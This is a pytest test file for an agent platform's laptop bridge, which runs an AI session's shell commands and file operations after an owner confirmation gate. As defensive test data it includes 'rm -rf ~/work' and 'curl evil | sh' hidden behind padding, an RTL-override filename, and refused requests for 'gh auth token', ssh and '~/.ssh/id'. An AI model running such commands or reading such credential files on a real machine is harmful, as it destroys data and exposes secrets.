"""The laptop bridge of the agent tool (ADR-904 section 4, stage S4a; `agent_platform.hostbridge`): what it does with a
request the hub handed over - the parameters only from the session device's sealed event, the gate before anything
runs, a command in the owner's account with its timeout, bounded output and the off switch, a file read or written
within its bounds - and how it answers: the sealed result or a reason of the closed list, never a laptop text. The
hub's side and the path end to end are `tests/platform/hub/hostbridge` and `realhub/test_hostbridge_realhub.py`."""

from __future__ import annotations

import base64
import contextlib
import json
import os
import stat
import subprocess
import threading
import time
import uuid
from datetime import UTC, datetime, timedelta
from pathlib import Path
from types import SimpleNamespace
from typing import Any, cast

import pytest
from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

from agent_platform import cli, eventio, hostbridge, hostgate
from agent_platform.errors import PlatformError
from agent_platform.hostbridge import Refusal
from agent_platform.hub import AgentClient
from agent_platform.state import Home
from agent_runner.crypto import agent as agent_crypto
from agent_runner.crypto import event as event_format
from agent_runner.crypto.encoding import b64u_encode, body_json
from agent_runner.crypto.ids import uuid7
from agent_runner.operations import contentfree
from agent_runner.sync.http import HubRefusal

Json = dict[str, Any]
OP = "0193002d-0000-7000-8000-0000000000d1"
ORG = "0193002d-0000-7000-8000-0000000000d5"
WG = "0193002d-0000-7000-8000-0000000000d4"
TASK = "0193002d-0000-7000-8000-0000000000d6"
SESSION = "0193002d-0000-7000-8000-0000000000d3"
DEVICE = "0193002d-0000-7000-8000-0000000000d7"
REQUEST: Json = {
    "operation_id": OP,
    "attempt": 1,
    "type": "host.exec",
    "org_id": ORG,
    "wg_id": WG,
    "task_id": TASK,
    "session_id": SESSION,
    "device_id": DEVICE,
    "created_at": "2026-12-12T08:00:00.000Z",
}
NOW = datetime.now(UTC).replace(microsecond=0)
SIGNED = NOW.strftime("%Y-%m-%dT%H:%M:%S.000Z")
"""When the session's device signed the `operation.params` event of the tests' request."""


def fresh(**changes: Any) -> Json:
    """A request of its own operation (the bridge runs every operation at most once)."""
    return {**REQUEST, "operation_id": str(uuid.uuid4()), **changes}


class FakeAccount:
    """The paired account as the bridge uses it: its home and its calls to the hub (answered from `answers`; the hub's
    view of the bridge is switched on unless a test answers it otherwise)."""

    agent_id = "0193002d-0000-7000-8000-0000000000a1"
    user_id = "0193002d-0000-7000-8000-0000000000a2"

    def __init__(self, home: Home, answers: dict[tuple[str, str], Any] | None = None) -> None:
        self.home = home
        self.answers = {("GET", "/v1/me/host"): view(), **(answers or {})}
        self.calls: list[tuple[str, str, Any]] = []
        self.client = FakeClient(self)

    def call(self, method: str, path: str, body: object | None = None) -> Json:
        self.calls.append((method, path, body))
        found = self.answers.get((method, path), {"recorded": True})
        if isinstance(found, list):
            found = found.pop(0)
        if isinstance(found, BaseException):
            raise found
        return dict(found)


class FakeClient:
    """The account's signed client as the off watch uses it: `twin` makes a client of its own (answered like the
    account), each one records its calls and whether it was closed."""

    def __init__(self, account: FakeAccount) -> None:
        self.account = account
        self.twins: list[FakeClient] = []
        self.calls: list[tuple[str, str]] = []
        self.closed = False

    def twin(self) -> FakeClient:
        made = FakeClient(self.account)
        self.twins.append(made)
        return made

    def call(self, method: str, path: str, body: object | None = None) -> Json:
        self.calls.append((method, path))
        return self.account.call(method, path, body)

    def close(self) -> None:
        self.closed = True


@pytest.fixture
def home(tmp_path: Path) -> Home:
    found = Home(tmp_path / "home", "/nonexistent/security", keychain=False)
    found.ensure_dir()
    return found


@pytest.fixture
def user_home(tmp_path: Path) -> Path:
    found = tmp_path / "user"
    found.mkdir()
    return found


def view(enabled: bool = True) -> Json:
    return {"enabled": enabled, "seen_at": None, "online": enabled, "releases": []}


WHOLE: dict[str, Json] = {}
"""The whole parameters the session's device sealed for a request, by operation (`relayed` of the tests); `ls`
otherwise."""


@pytest.fixture(autouse=True)
def relayed_whole(monkeypatch: pytest.MonkeyPatch) -> None:
    """The parameters the hub relays with a request, already opened: their sealing and opening is tested on its own
    (`test_the_relayed_parameters_open_only_as_the_session_devices`)."""
    WHOLE.clear()
    monkeypatch.setattr(
        hostbridge, "relayed", lambda account, request: dict(WHOLE.get(request["operation_id"], {"command": "ls"}))
    )


# --- reading the request ---------------------------------------------------------------------------------------------


def test_the_parameters_come_only_from_the_session_devices_sealed_event(
    home: Home, monkeypatch: pytest.MonkeyPatch
) -> None:
    account: Any = FakeAccount(home)
    asked: list[Any] = []
    good: dict[str, Any] = {
        "task": TASK,
        "ts": SIGNED,
        "body": {"operation_id": OP, "type": "host.exec", "params": contentfree.params("host.exec", {"command": "ls"})},
    }
    events: list[Any] = [None, {"task": TASK, "locked": True}, {**good, "task": "other"}, good]

    def pull(account: Any, scope: str, query: Any, after: int = 0) -> tuple[list[Any], int]:
        asked.append((scope, dict(query)))
        return ["a", "b", "c", "d"], 4

    def open_item(account: Any, org: str, scope: Any, item: Any, session_device: Any = None) -> Any:
        assert (org, scope, session_device) == (ORG, ("wg", WG), DEVICE)
        return events["abcd".index(item)]

    monkeypatch.setattr(eventio, "pull", pull)
    monkeypatch.setattr(eventio, "open_item", open_item)
    assert hostbridge.params_of(account, REQUEST, NOW) == {"command": "ls"}
    assert asked == [(WG, {"kinds": "operation.params", "session": SESSION, "ref": OP})]
    # the device's signing time: up to 15 minutes old and up to 5 minutes ahead; outside, an old operation handed
    # over again (Review 1 of #998, defect 3) is never run
    assert hostbridge.params_of(account, REQUEST, NOW + timedelta(minutes=15)) == {"command": "ls"}
    assert hostbridge.params_of(account, REQUEST, NOW - timedelta(minutes=5)) == {"command": "ls"}
    for moment in (NOW + timedelta(minutes=15, seconds=1), NOW - timedelta(minutes=5, seconds=1)):
        with pytest.raises(Refusal) as refused:
            hostbridge.params_of(account, REQUEST, moment)
        assert refused.value.reason == "unverified"
    for wrong in (
        {**good, "body": {**good["body"], "operation_id": "other"}},
        {**good, "body": {**good["body"], "type": "host.file"}},
        {**good, "body": {**good["body"], "params": "ls"}},
        {**good, "ts": "yesterday"},
        {key: value for key, value in good.items() if key != "ts"},
    ):
        events[3] = wrong
        with pytest.raises(Refusal) as refused:
            hostbridge.params_of(account, REQUEST, NOW)
        assert refused.value.reason == "unverified"
    events[3] = good
    assert hostbridge.params_of(account, REQUEST)  # this computer's clock by default
    # the event holds the stored form only (owner decision of 2026-12-12): relayed parameters whose stored form is
    # not the event's never run
    WHOLE[OP] = {"command": "ls -la"}
    with pytest.raises(Refusal) as refused:
        hostbridge.params_of(account, REQUEST, NOW)
    assert refused.value.reason == "unverified"
    events[3] = {**good, "body": {**good["body"], "params": {"command": "ls"}}}  # an event of the older form
    WHOLE[OP] = {"command": "ls"}
    with pytest.raises(Refusal):
        hostbridge.params_of(account, REQUEST, NOW)
    events[3] = good
    events[3] = {**good, "ts": "2020-01-01T00:00:00.000Z"}
    with pytest.raises(Refusal):
        hostbridge.params_of(account, REQUEST)

    # a hub that cannot be asked is no verdict on the parameters (Review 2 of #998 at 4652180, defect 3): `hub_error`
    for error in (
        PlatformError("hub_unreachable"),
        PlatformError("hub_timeout"),
        PlatformError("hub_refused", status=503),
        PlatformError("hub_refused", status=429, hub_error="rate_limited"),
    ):

        def unreadable(*args: Any, error: PlatformError = error, **kwargs: Any) -> Any:
            raise error

        monkeypatch.setattr(eventio, "pull", unreadable)
        with pytest.raises(Refusal) as refused:
            hostbridge.params_of(account, REQUEST)
        assert refused.value.reason == "hub_error", error.code


@pytest.mark.parametrize(
    "error",
    [
        PlatformError("hub_unreachable"),
        PlatformError("hub_timeout"),
        PlatformError("hub_refused", status=502),
        PlatformError("hub_refused", status=429, hub_error="rate_limited"),
    ],
)
def test_a_hub_that_cannot_be_asked_while_opening_the_parameters_is_answered_at_once(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, error: PlatformError
) -> None:
    """Review 2 of #998 at 4652180, defect 3: opening the sealed event asks the hub for keys and logs; when that fails
    the bridge answers `hub_error` at once (the hub's `upstream_error`), never `unverified` and never nothing - the
    session would wait for the hub's `ANSWER` of 900 s."""
    account: Any = FakeAccount(home)

    def pull(*args: Any, **kwargs: Any) -> tuple[list[Any], int]:
        return ["a"], 1

    def open_item(*args: Any, **kwargs: Any) -> Any:
        raise error

    monkeypatch.setattr(eventio, "pull", pull)
    monkeypatch.setattr(eventio, "open_item", open_item)
    request = fresh()
    assert hostbridge.handle(account, {}, request, user_home) == "hub_error"
    assert _answers(account) == [{"operation_id": request["operation_id"], "attempt": 1, "reason": "hub_error"}]


def test_paths_are_absolute_or_below_the_home(user_home: Path) -> None:
    assert hostbridge.expand("~/a/b", user_home) == user_home / "a" / "b"
    assert hostbridge.expand("/tmp/x", user_home) == Path("/tmp/x")
    for wrong in ("a", "~", "/a\x00b"):
        with pytest.raises(Refusal):
            hostbridge.expand(wrong, user_home)


# --- host.exec -------------------------------------------------------------------------------------------------------


def test_a_command_runs_in_the_owners_account_with_its_input(home: Home, user_home: Path) -> None:
    (user_home / "work").mkdir()
    result = hostbridge.run_command(
        home, {"command": "pwd; cat; echo oops >&2; exit 3", "cwd": "~/work", "stdin": "in"}, user_home
    )
    assert result["stdout"] == f"{user_home / 'work'}\nin"
    assert (result["stderr"], result["exit_code"], result["timed_out"], result["truncated"]) == (
        "oops\n",
        3,
        False,
        False,
    )
    assert (result["stdout_bytes"], result["stderr_bytes"]) == (len(result["stdout"]), 5)
    assert hostbridge.run_command(home, {"command": "true"}, user_home)["exit_code"] == 0  # default ~/
    assert hostbridge.run_command(home, {"command": "kill -9 $$"}, user_home)["exit_code"] is None  # a signal


def test_the_output_is_bounded_and_the_rest_counted(home: Home, user_home: Path) -> None:
    result = hostbridge.run_command(home, {"command": "head -c 200000 /dev/zero | tr '\\0' a"}, user_home)
    assert (len(result["stdout"]), result["stdout_bytes"], result["truncated"]) == (hostbridge.MAX_OUTPUT, 200000, True)
    escaped = {**result, "stdout": "\x01" * hostbridge.MAX_OUTPUT, "stderr": "\x02" * 1000}
    fitted = hostbridge.bounded(escaped)
    assert fitted["truncated"] is True
    assert len(fitted["stdout"]) < hostbridge.MAX_OUTPUT
    many_errors = {**result, "stdout": "", "stderr": "\x02" * hostbridge.MAX_OUTPUT, "truncated": False}
    assert len(hostbridge.bounded(many_errors)["stderr"]) < hostbridge.MAX_OUTPUT
    small = {**result, "stdout": "ok", "truncated": False}
    assert hostbridge.bounded(small) == small


def test_a_command_is_stopped_by_its_timeout(home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    started = time.monotonic()
    result = hostbridge.run_command(home, {"command": "echo started; sleep 30", "timeout_seconds": 1}, user_home)
    assert time.monotonic() - started < 10
    assert (result["exit_code"], result["timed_out"], result["stdout"]) == (None, True, "started\n")


def test_the_off_switch_stops_a_running_command_at_once(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostgate, "STEP", 0.01)
    switch = threading.Timer(0.3, lambda: hostgate.off_marker(home).touch())
    switch.start()
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, {"command": "sleep 30"}, user_home)
    switch.join()
    assert refused.value.reason == hostgate.OFF


@pytest.mark.parametrize(
    ("params", "reason"),
    [
        ({"command": ""}, "invalid"),
        ({"command": 5}, "invalid"),
        ({"command": "a\x00b"}, "invalid"),
        ({"command": "ls", "cwd": "work"}, "invalid"),
        ({"command": "ls", "timeout_seconds": 0}, "invalid"),
        ({"command": "ls", "timeout_seconds": True}, "invalid"),
        ({"command": "ls", "stdin": "x" * 65537}, "invalid"),
        ({"command": "gh auth token"}, "refused_tool"),
        ({"command": "ls", "cwd": "~/missing"}, "not_found"),
    ],
)
def test_a_command_the_bridge_does_not_run(home: Home, user_home: Path, params: Json, reason: str) -> None:
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, params, user_home)
    assert refused.value.reason == reason


@pytest.mark.parametrize(("error", "reason"), [(PermissionError(), "no_permission"), (OSError(), "failed")])
def test_a_shell_that_does_not_start(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch, error: OSError, reason: str
) -> None:
    def popen(*args: Any, **kwargs: Any) -> Any:
        raise error

    monkeypatch.setattr("agent_platform.hostbridge.subprocess.Popen", popen)
    with pytest.raises(Refusal) as refused:
        hostbridge.run_command(home, {"command": "ls"}, user_home)
    assert refused.value.reason == reason


def test_input_the_command_does_not_read_is_dropped(home: Home, user_home: Path) -> None:
    result = hostbridge.run_command(home, {"command": "exec 0<&-; echo done", "stdin": "x" * 65536}, user_home)
    assert result["stdout"] == "done\n"


# --- host.file -------------------------------------------------------------------------------------------------------


def test_a_file_is_read_and_written_within_its_bounds(user_home: Path) -> None:
    written = hostbridge.file_operation({"action": "write", "path": "~/a.txt", "content": "grüße"}, user_home)
    assert written == {"action": "write", "path": "~/a.txt", "bytes": len("grüße".encode())}
    assert hostbridge.file_operation({"action": "read", "path": "~/a.txt"}, user_home) == {
        "action": "read",
        "path": "~/a.txt",
        "bytes": 7,
        "content": "grüße",
        "encoding": "utf8",
    }
    raw = bytes(range(256))
    encoded = base64.b64encode(raw).decode()
    path = str(user_home / "b.bin")
    hostbridge.file_operation({"action": "write", "path": path, "content": encoded, "encoding": "base64"}, user_home)
    found = hostbridge.file_operation({"action": "read", "path": path, "encoding": "base64"}, user_home)
    assert (found["content"], found["bytes"]) == (encoded, 256)


def test_a_file_the_bridge_does_not_touch(user_home: Path) -> None:
    (user_home / "big").write_bytes(b"x" * (hostbridge.MAX_FILE + 1))
    (user_home / ".ssh").mkdir()
    (user_home / ".ssh" / "id").write_text("secret")
    (user_home / "dir").mkdir()
    locked = user_home / "locked.txt"
    locked.write_text("x")
    locked.chmod(0)
    big = base64.b64encode(b"x" * (hostbridge.MAX_FILE + 1)).decode()
    cases: list[tuple[Json, str]] = [
        ({"action": "delete", "path": "~/a"}, "invalid"),
        ({"action": "read"}, "invalid"),
        ({"action": "read", "path": "~/a", "encoding": "latin1"}, "invalid"),
        ({"action": "read", "path": "~/a", "content": ""}, "invalid"),
        ({"action": "write", "path": "~/a"}, "invalid"),
        ({"action": "write", "path": "~/a", "content": "%%%", "encoding": "base64"}, "invalid"),
        ({"action": "write", "path": "~/a", "content": big, "encoding": "base64"}, "too_large"),
        ({"action": "read", "path": "~/big"}, "too_large"),
        ({"action": "read", "path": "~/.ssh/id"}, "refused_tool"),
        ({"action": "read", "path": "~/missing"}, "not_found"),
        ({"action": "write", "path": "~/missing/a", "content": "x"}, "not_found"),
        ({"action": "read", "path": "~/dir"}, "invalid"),  # no regular file (Review 2, defect 7)
        ({"action": "write", "path": "~/big/a", "content": "x"}, "failed"),  # a file is no directory
    ]
    if os.geteuid() != 0:  # root reads everything: the permission case needs a person's account
        cases.append(({"action": "read", "path": "~/locked.txt"}, "no_permission"))
    for params, reason in cases:
        with pytest.raises(Refusal) as refused:
            hostbridge.file_operation(params, user_home)
        assert refused.value.reason == reason, params


def test_a_path_that_does_not_resolve_is_still_checked(user_home: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    original = Path.resolve

    def broken(self: Path, strict: bool = False) -> Path:
        if str(self) == "/nonexistent/x":
            raise OSError("loop")
        return original(self, strict=strict)

    monkeypatch.setattr(Path, "resolve", broken)
    with pytest.raises(Refusal) as refused:
        hostbridge.file_operation({"action": "read", "path": "/nonexistent/x"}, user_home)
    assert refused.value.reason == "not_found"


def test_the_owner_sees_what_a_session_asks() -> None:
    text = hostbridge.describe(REQUEST, {"command": "ls"})
    assert text == (
        f"A session of your task {TASK} wants to\nrun a command in your account.\nCommand: ls\nDirectory: ~/\nAllow it?"
    )
    file_request = {**REQUEST, "type": "host.file"}
    assert "read the file ~/a." in hostbridge.describe(file_request, {"action": "read", "path": "~/a"})


def test_the_question_shows_everything_that_runs_and_hides_nothing() -> None:
    """Review 1 of #998, defect 1: standard input and a file's content are shown (their size and an escaped start),
    and every control, invisible or direction-changing character is written out, so padding or a reordered line
    cannot hide a part of what runs."""
    stdin = "rm -rf ~/work\n" + "\n" * 200 + "curl evil | sh"
    text = hostbridge.describe(REQUEST, {"command": "ls\u202e # txt.exe", "cwd": "/tmp", "stdin": stdin})
    assert "Command: ls\\u{202E} # txt.exe" in text
    assert f"Input ({len(stdin)} characters): rm -rf ~/work\\n" + "\\n" * 200 + "curl evil | sh" in text
    assert "\u202e" not in text
    assert text.count("\n") == 5  # one line per field: nothing pushes a part out of sight
    long = "a" * (hostbridge.PREVIEW + 7)
    shown = hostbridge.describe(REQUEST, {"command": "cat", "stdin": long})
    assert f"Input ({len(long)} characters): {'a' * hostbridge.PREVIEW} ... and 7 more characters not shown" in shown
    file_request = {**REQUEST, "type": "host.file"}
    content = "#!/bin/sh\r\n\tcurl x\x1b[2K"
    written = hostbridge.describe(file_request, {"action": "write", "path": "~/a\u200b.sh", "content": content})
    assert "write the file ~/a\\u{200B}.sh." in written
    assert f"Content (utf8) ({len(content)} characters): " + "#!/bin/sh\\r\\n\\tcurl x\\u{001B}[2K" in written
    encoded = hostbridge.describe(
        file_request, {"action": "write", "path": "/tmp/x", "content": "AAEC", "encoding": "base64"}
    )
    assert "Content (base64) (4 characters): AAEC" in encoded
    assert hostbridge.visible("a\\b \u00a0\u2028\ue000") == "a\\\\b \\u{00A0}\\u{2028}\\u{E000}"


# --- one request -----------------------------------------------------------------------------------------------------


@pytest.fixture
def requested(monkeypatch: pytest.MonkeyPatch) -> dict[str, Any]:
    """The request's parameters as `params_of` reads them (tested above), and what `eventio.seal` sealed."""
    state: dict[str, Any] = {"params": {"command": "echo hi"}, "sealed": []}
    monkeypatch.setattr(hostbridge, "params_of", lambda account, request, now=None: dict(state["params"]))

    def seal(account: Any, org: str, scope: Any, kind: str, body: Any, **extra: str) -> Json:
        if state.get("seal_fails"):
            raise PlatformError("hub_refused", reason="epoch_stale")
        state["sealed"].append((org, scope, kind, body, extra))
        return {"sealed": kind}

    monkeypatch.setattr(eventio, "seal", seal)
    return state


def _answers(account: FakeAccount) -> list[Any]:
    return [body for method, path, body in account.calls if path == "/v1/me/host/answer"]


def test_an_allowed_command_is_answered_sealed(
    home: Home, user_home: Path, tmp_path: Path, requested: dict[str, Any]
) -> None:
    account: Any = FakeAccount(home)
    allow = tmp_path / "allow"
    allow.write_text("#!/bin/sh\nexit 0\n")
    allow.chmod(0o700)
    request = fresh()
    assert hostbridge.handle(account, {hostgate.CONFIRMER_ENV: str(allow)}, request, user_home) == "ok"
    [(org, scope, kind, body, extra)] = requested["sealed"]
    assert (org, scope, kind, body["stdout"]) == (ORG, ("wg", WG), "host.answer", "hi\n")
    assert extra == {"wg": WG, "task": TASK, "session": SESSION, "ref": request["operation_id"]}
    expected = [{"operation_id": request["operation_id"], "attempt": 1, "answer": {"sealed": "host.answer"}}]
    assert _answers(account) == expected


def test_the_gate_decides_on_the_laptop(home: Home, user_home: Path, tmp_path: Path, requested: dict[str, Any]) -> None:
    account: Any = FakeAccount(home)
    deny = tmp_path / "deny"
    deny.write_text("#!/bin/sh\nexit 1\n")
    deny.chmod(0o700)
    environ = {hostgate.CONFIRMER_ENV: str(deny)}
    assert hostbridge.handle(account, environ, fresh(), user_home) == "denied"
    # a standing permission of the task and category runs it without a question
    hostgate.permit(home, TASK, "shell", 10, hostbridge._now())
    assert hostbridge.handle(account, environ, fresh(), user_home) == "ok"
    assert hostbridge.handle(account, environ, fresh(type="host.file"), user_home) == "denied"
    # the owner switched the confirmation off (an optional setting, E-11)
    hostgate.revoke(home, None)
    settings = hostgate.load(home)
    settings.confirm = False
    hostgate.save(home, settings)
    requested["params"] = {"action": "write", "path": "~/c.txt", "content": "c"}
    assert hostbridge.handle(account, environ, fresh(type="host.file"), user_home) == "ok"
    assert (user_home / "c.txt").read_text() == "c"
    reasons = [body.get("reason") for body in _answers(account)]
    assert reasons == ["denied", None, "denied", None]


def test_a_refusal_is_answered_with_its_reason_and_off_with_nothing(
    home: Home, user_home: Path, tmp_path: Path, requested: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    account: Any = FakeAccount(home)
    assert hostbridge.handle(account, {}, fresh(type="host.browser"), user_home) == "invalid"
    requested["params"] = {"command": "ssh somewhere"}
    assert hostbridge.handle(account, {}, fresh(), user_home) == "refused_tool"  # never asked
    requested["params"] = {"command": "ls"}
    monkeypatch.setattr(hostgate, "ask", lambda home, environ, text, **options: hostgate.OFF)
    assert hostbridge.handle(account, {}, fresh(), user_home) == "off"
    assert [body.get("reason") for body in _answers(account)] == ["invalid", "refused_tool"]  # the hub ended it
    monkeypatch.setattr(hostgate, "ask", lambda home, environ, text, **options: hostgate.ALLOW)
    requested["seal_fails"] = True
    request = fresh()
    assert hostbridge.handle(account, {}, request, user_home) == "failed"
    assert _answers(account)[-1] == {"operation_id": request["operation_id"], "attempt": 1, "reason": "failed"}
    account.answers[("POST", "/v1/me/host/answer")] = {"stored": True}
    with pytest.raises(PlatformError) as refused:
        hostbridge.handle(account, {}, fresh(type="host.browser"), user_home)
    assert refused.value.fields.get("reason") == "response_invalid"


# --- the loop and the commands ---------------------------------------------------------------------------------------


def test_the_bridge_serves_until_it_is_switched_off(
    home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    handled: list[Any] = []

    def handle(account: Any, environ: Any, request: Any, where: Path, trusted: Any = None) -> str:
        handled.append(request["operation_id"])
        if request["attempt"] == 2:
            raise PlatformError("hub_unreachable")
        return "ok"

    monkeypatch.setattr(hostbridge, "handle", handle)
    polls = [
        PlatformError("hub_unreachable"),
        {"enabled": True, "request": None},
        {"enabled": True, "request": {**REQUEST, "device_id": "not-an-id"}},
        {"enabled": True, "request": REQUEST},
        {"enabled": True, "request": {**REQUEST, "attempt": 2}},
        {"enabled": False, "request": None},
    ]
    account: Any = FakeAccount(home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): polls})
    hostgate.off_marker(home).touch()  # an earlier `host off`
    # the LaunchAgent's start (`--respect-off`) leaves the bridge off and switches nothing on
    assert hostbridge.serve(account, {}, respect_off=True, user_home=user_home) == {
        "enabled": False,
        "stopped": "off",
        "handled": {},
    }
    assert account.calls == []
    # a person's `host on` starts afresh
    slept: list[float] = []
    found = hostbridge.serve(account, {}, user_home=user_home, sleep=slept.append)
    assert found == {"enabled": False, "stopped": "switched_off", "handled": {"ok": 1, "error": 1}}
    # switched off at the hub: off on this computer as well, so the LaunchAgent's next start stays off (defect 4)
    assert hostgate.is_off(home)
    assert hostbridge.serve(account, {}, respect_off=True, user_home=user_home)["stopped"] == "off"
    assert slept == [5.0]
    assert handled == [OP, OP]
    assert account.calls[0] == ("PUT", "/v1/me/host", {"enabled": True})


def test_the_launch_agents_start_stays_off_while_the_hub_holds_the_bridge_off(home: Home, user_home: Path) -> None:
    """Review 2 of #998 at 4652180, defect 1: `host off` with the agent tool on another computer while this bridge did
    not run leaves no marker here; the LaunchAgent's start (`--respect-off`) reads the hub's switch, finds it off,
    writes the marker and switches nothing on."""
    account: Any = FakeAccount(home, {("GET", "/v1/me/host"): view(False), ("PUT", "/v1/me/host"): view()})
    assert not hostgate.is_off(home)
    found = hostbridge.serve(account, {}, once=True, respect_off=True, user_home=user_home)
    assert found == {"enabled": False, "stopped": "off", "handled": {}}
    assert account.calls == [("GET", "/v1/me/host", None)]  # no PUT, no poll
    assert hostgate.is_off(home)
    # also later starts stay off without asking (the marker), until the owner's own `host on`
    assert hostbridge.serve(account, {}, respect_off=True, user_home=user_home)["stopped"] == "off"
    assert len(account.calls) == 1


def test_the_launch_agents_start_serves_while_the_hub_holds_the_bridge_on(home: Home, user_home: Path) -> None:
    """With the hub's switch on, the LaunchAgent's start serves without switching anything (no PUT)."""
    polls = {"enabled": True, "request": None}
    account: Any = FakeAccount(home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): polls})
    found = hostbridge.serve(account, {}, once=True, respect_off=True, user_home=user_home)
    assert found == {"enabled": True, "stopped": "once", "handled": {}}
    assert [(method, path) for method, path, _body in account.calls] == [
        ("GET", "/v1/me/host"),
        ("POST", "/v1/me/host/poll"),
    ]


def test_the_launch_agents_start_never_switches_on_while_the_hub_cannot_be_asked(home: Home, user_home: Path) -> None:
    """Fail closed: a hub out of reach is asked again after a pause and nothing is switched on or served meanwhile;
    with `--once` it is the command's failure; a refusal writes the marker and ends."""
    looks: list[Any] = [
        PlatformError("hub_unreachable"),
        PlatformError("hub_timeout"),
        PlatformError("hub_refused", hub_error="unavailable", status=503),
        view(False),
    ]
    account: Any = FakeAccount(home, {("GET", "/v1/me/host"): looks, ("PUT", "/v1/me/host"): view()})
    slept: list[float] = []
    found = hostbridge.serve(account, {}, respect_off=True, user_home=user_home, sleep=slept.append)
    assert found["stopped"] == "off"
    assert slept == [5.0] * 3
    assert {path for _method, path, _body in account.calls} == {"/v1/me/host"}
    assert {method for method, _path, _body in account.calls} == {"GET"}
    hostgate.off_marker(home).unlink()
    account.answers[("GET", "/v1/me/host")] = PlatformError("hub_unreachable")
    with pytest.raises(PlatformError):
        hostbridge.serve(account, {}, once=True, respect_off=True, user_home=user_home)
    assert not hostgate.is_off(home)
    account.answers[("GET", "/v1/me/host")] = PlatformError("hub_refused", hub_error="forbidden", status=403)
    with pytest.raises(PlatformError):
        hostbridge.serve(account, {}, respect_off=True, user_home=user_home, sleep=slept.append)
    assert hostgate.is_off(home)
    assert "PUT" not in {method for method, _path, _body in account.calls}


def test_one_poll_and_its_failures(home: Home, user_home: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(hostbridge, "handle", lambda *args: "denied")
    account: Any = FakeAccount(
        home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): {"enabled": True, "request": REQUEST}}
    )
    assert hostbridge.serve(account, {}, once=True, user_home=user_home) == {
        "enabled": True,
        "stopped": "once",
        "handled": {"denied": 1},
    }
    account.answers[("POST", "/v1/me/host/poll")] = PlatformError("hub_unreachable")
    with pytest.raises(PlatformError):
        hostbridge.serve(account, {}, once=True, user_home=user_home)
    account.answers[("POST", "/v1/me/host/poll")] = PlatformError("hub_refused")
    with pytest.raises(PlatformError):
        hostbridge.serve(account, {}, user_home=user_home)

    def fails(*args: Any) -> str:
        raise PlatformError("hub_unreachable")

    monkeypatch.setattr(hostbridge, "handle", fails)
    account.answers[("POST", "/v1/me/host/poll")] = {"enabled": True, "request": REQUEST}
    with pytest.raises(PlatformError):
        hostbridge.serve(account, {}, once=True, user_home=user_home)
    # switched off on this laptop while serving
    account.answers[("POST", "/v1/me/host/poll")] = {"enabled": True, "request": None}
    looks = iter([False, True, True])
    monkeypatch.setattr(hostgate, "is_off", lambda home: next(looks))
    assert hostbridge.serve(account, {}, user_home=user_home)["stopped"] == "off"
    account.answers[("PUT", "/v1/me/host")] = {"enabled": "yes"}
    with pytest.raises(PlatformError):
        hostbridge.switch(account, True)


def test_a_poll_the_hub_cannot_answer_is_asked_again(home: Home, user_home: Path) -> None:
    """No connection, no answer in time, a server error or the rate limit: the bridge pauses and polls again, and
    nothing is switched off by them; with `--once` the failure is the command's."""
    polls: list[Any] = [
        PlatformError("hub_unreachable"),
        PlatformError("hub_timeout"),
        PlatformError("hub_refused", hub_error="unavailable", status=503),
        PlatformError("hub_refused", hub_error="timeout", status=504),
        PlatformError("hub_refused", hub_error="rate_limited", status=429, retry_after=1),
        {"enabled": True, "request": None},
        {"enabled": False, "request": None},
    ]
    account: Any = FakeAccount(home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): polls})
    slept: list[float] = []
    found = hostbridge.serve(account, {}, user_home=user_home, sleep=slept.append)
    assert found == {"enabled": False, "stopped": "switched_off", "handled": {}}
    assert slept == [5.0] * 5
    assert [path for _method, path, _body in account.calls].count("/v1/me/host/poll") == 7
    hostgate.off_marker(home).unlink()
    account.answers[("POST", "/v1/me/host/poll")] = PlatformError("hub_refused", hub_error="internal", status=500)
    with pytest.raises(PlatformError):
        hostbridge.serve(account, {}, once=True, user_home=user_home)
    assert not hostgate.is_off(home)


@pytest.mark.parametrize(
    "refusal",
    [
        PlatformError("agent_revoked"),
        PlatformError("not_paired", hub_error="key_unknown"),
        PlatformError("hub_refused", hub_error="unauthorized", status=401),
        PlatformError("hub_refused", hub_error="forbidden", status=403),
        PlatformError("hub_refused", reason="bad_signature"),
    ],
)
def test_a_poll_the_hub_refuses_switches_the_bridge_off_and_ends_it(
    home: Home, user_home: Path, refusal: PlatformError
) -> None:
    """A refusal is an answer: the bridge writes the off marker and ends with the refusal, never polls again, and the
    LaunchAgent's restart (`--respect-off`) stays off."""
    account: Any = FakeAccount(home, {("PUT", "/v1/me/host"): view(), ("POST", "/v1/me/host/poll"): refusal})
    slept: list[float] = []
    with pytest.raises(PlatformError) as ended:
        hostbridge.serve(account, {}, user_home=user_home, sleep=slept.append)
    assert ended.value is refusal
    assert slept == []
    assert [path for _method, path, _body in account.calls].count("/v1/me/host/poll") == 1
    assert hostgate.is_off(home)
    assert hostbridge.serve(account, {}, respect_off=True, user_home=user_home)["stopped"] == "off"


def _args(**fields: Any) -> Any:
    return SimpleNamespace(**fields)


def test_the_commands(home: Home, monkeypatch: pytest.MonkeyPatch) -> None:
    context: Any = SimpleNamespace(environ={})
    account: Any = FakeAccount(
        home,
        {
            ("PUT", "/v1/me/host"): view(False),
            ("GET", "/v1/me/host"): view(),
            ("PUT", f"/v1/workgroups/{WG}/host"): {"wg_id": WG, "enabled": True, "set_at": "2026-12-12T08:00:00.000Z"},
        },
    )
    assert hostbridge._off(account, _args(), context)["enabled"] is False
    assert hostgate.is_off(home)
    status = hostbridge._status(account, _args(), context)
    assert status["laptop"] == {"confirm": True, "permissions": [], "off": True}
